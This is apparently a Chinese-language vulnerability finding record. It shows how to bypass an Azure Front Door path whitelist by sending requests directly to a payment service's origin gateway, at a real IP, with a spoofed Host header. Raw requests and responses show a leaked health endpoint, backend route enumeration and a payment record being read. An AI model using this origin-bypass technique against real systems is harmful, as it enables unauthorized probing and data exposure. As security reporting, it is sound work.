# 复现记录：Front Door 前缀白名单下的源站直连 —— /readiness 健康态泄露 + 任意路由枚举

## 结论
- 子域 `business-payments.<TARGET>` 在 Azure Front Door 边缘按**路径前缀白名单**放行：仅 `/payment*`、`/check-payment-method*` 可达，其余路径统一 `403` + 1484B 拦截页（`x-azure-ref`、`x-cache: CONFIG_NOCACHE`）。
- 绕过方式：直连其源站 Azure Application Gateway `52.254.111.198`（主机名 `appgweast.<TARGET>`），携带 `Host: business-payments.<TARGET>`，后端 Go 服务对**任意路径**直接作答 —— 边缘白名单完全失效。
- 匿名收益：
  1. `GET /readiness` → **200 / 60B**，正文 `{"podname":"","healths":[{"name":"postgres","status":"ok"}]}`，响应头 `x-source: bb`、`cache-control: no-cache, no-store, ...`。泄露 K8s pod 标识字段与 PostgreSQL 依赖健康状态。
  2. 未放行路由可枚举：`/health`、`/openapi.json` 等回 **404 / 19B / x-source: bb /「404 page not found」**（后端式 404），而同一路径经 FD 前置是 403 + 1484B。**响应形态差异就是「已到达后端」的判据**，后续探测不必再猜 FD 规则。
- 另：`/debug/pprof/` → 403 / 581B / `Server: Microsoft-Azure-Application-Gateway/v2`，属 AGW **自身** WAF 关键字规则二次拦截，17 种编码/大小写变体均无效，pprof 在本环境不可达。
- 三次复测与 2026-11-09（finding_id=797）的独立 curl 复测结果一致。

## 原始请求/回显（2026-11-11 08:0x UTC+8，python3 requests verify=False，间隔≥3.2s）

### 1) 源站 vhost 成立（白名单路径，返回业务数据）
```
GET https://52.254.111.198/payment/c1f8c7b2-5028-47e5-ae6a-d8f736947dc0 HTTP/1.1
Host: business-payments.<TARGET>

HTTP 200  237B
{"payment_id":"c1f8c7b2-...","business_name":"DigitalShop","amount":"$ 350,00", ...}
```
> 注：`/payment*` 本来就在白名单内，经 FD 也能读；它在这里的作用只是**证明源站 AGW 认这个 Host 并反代到真实后端**。

### 2) 白名单外路径经源站到达后端 → 后端式 404
```
GET https://52.254.111.198/health HTTP/1.1
Host: business-payments.<TARGET>

HTTP 404  19B
x-source: bb
404 page not found
```

### 3) 同样 /health 经 FD（对照：被白名单拦）
```
GET https://business-payments.<TARGET>/health  ->  HTTP 403  1484B（Azure Front Door 拦截页）
```

### 4) 匿名读运行时/依赖健康态（核心泄露）
```
GET https://52.254.111.198/readiness HTTP/1.1
Host: business-payments.<TARGET>

HTTP 200  60B
{"podname":"","healths":[{"name":"postgres","status":"ok"}]}
```

### 5) AGW 自身 WAF 二次拦截（pprof 不可达）
```
GET https://52.254.111.198/debug/pprof/ HTTP/1.1
Host: business-payments.<TARGET>

HTTP 403  581B
Server: Microsoft-Azure-Application-Gateway/v2
```

## 判据速查（按响应形态分流，别只看状态码）
| 响应 | 判定 |
|---|---|
| 403 + 1484B + `x-azure-ref`/`x-cache` | FD 边缘白名单拦截，Host/SNI 未命中源站或路径未放行 |
| 403 + 581B + `Server: Microsoft-Azure-Application-Gateway/v2` | AGW 自身 WAF 关键字规则（如 /debug*），编码/大小写基本无解 |
| 404 + 19B + `x-source: bb` +「404 page not found」 | **已到后端**，路由不存在，可判定 |
| 200 + `x-source: bb` | 后端真实存在且匿名可达，取回显 |

## 前置条件
- 无需认证 / 凭据 / 会话 / 验证码。
- 已知该子域源站 AGW 的 IP/主机名（本例 52.254.111.198 / appgweast.<TARGET>；api.<TARGET> 同源站）。
- URL 指向 AGW、Host 头写业务子域；本机代理需 `--noproxy '*'`（python `trust_env=False`）。

## 价值
- 边缘前缀白名单被整体旁路：WAF/网关策略不再限制探测面，任意后端路由可直接探；
- 后端运行时与依赖（K8s pod + PostgreSQL）对外可见，可做指纹、存活与框架选型判断；
- 同一 AGW + Host 手法可横向套用到同源站其他被 FD 隐藏的子域（同类已验证：consent 服务）。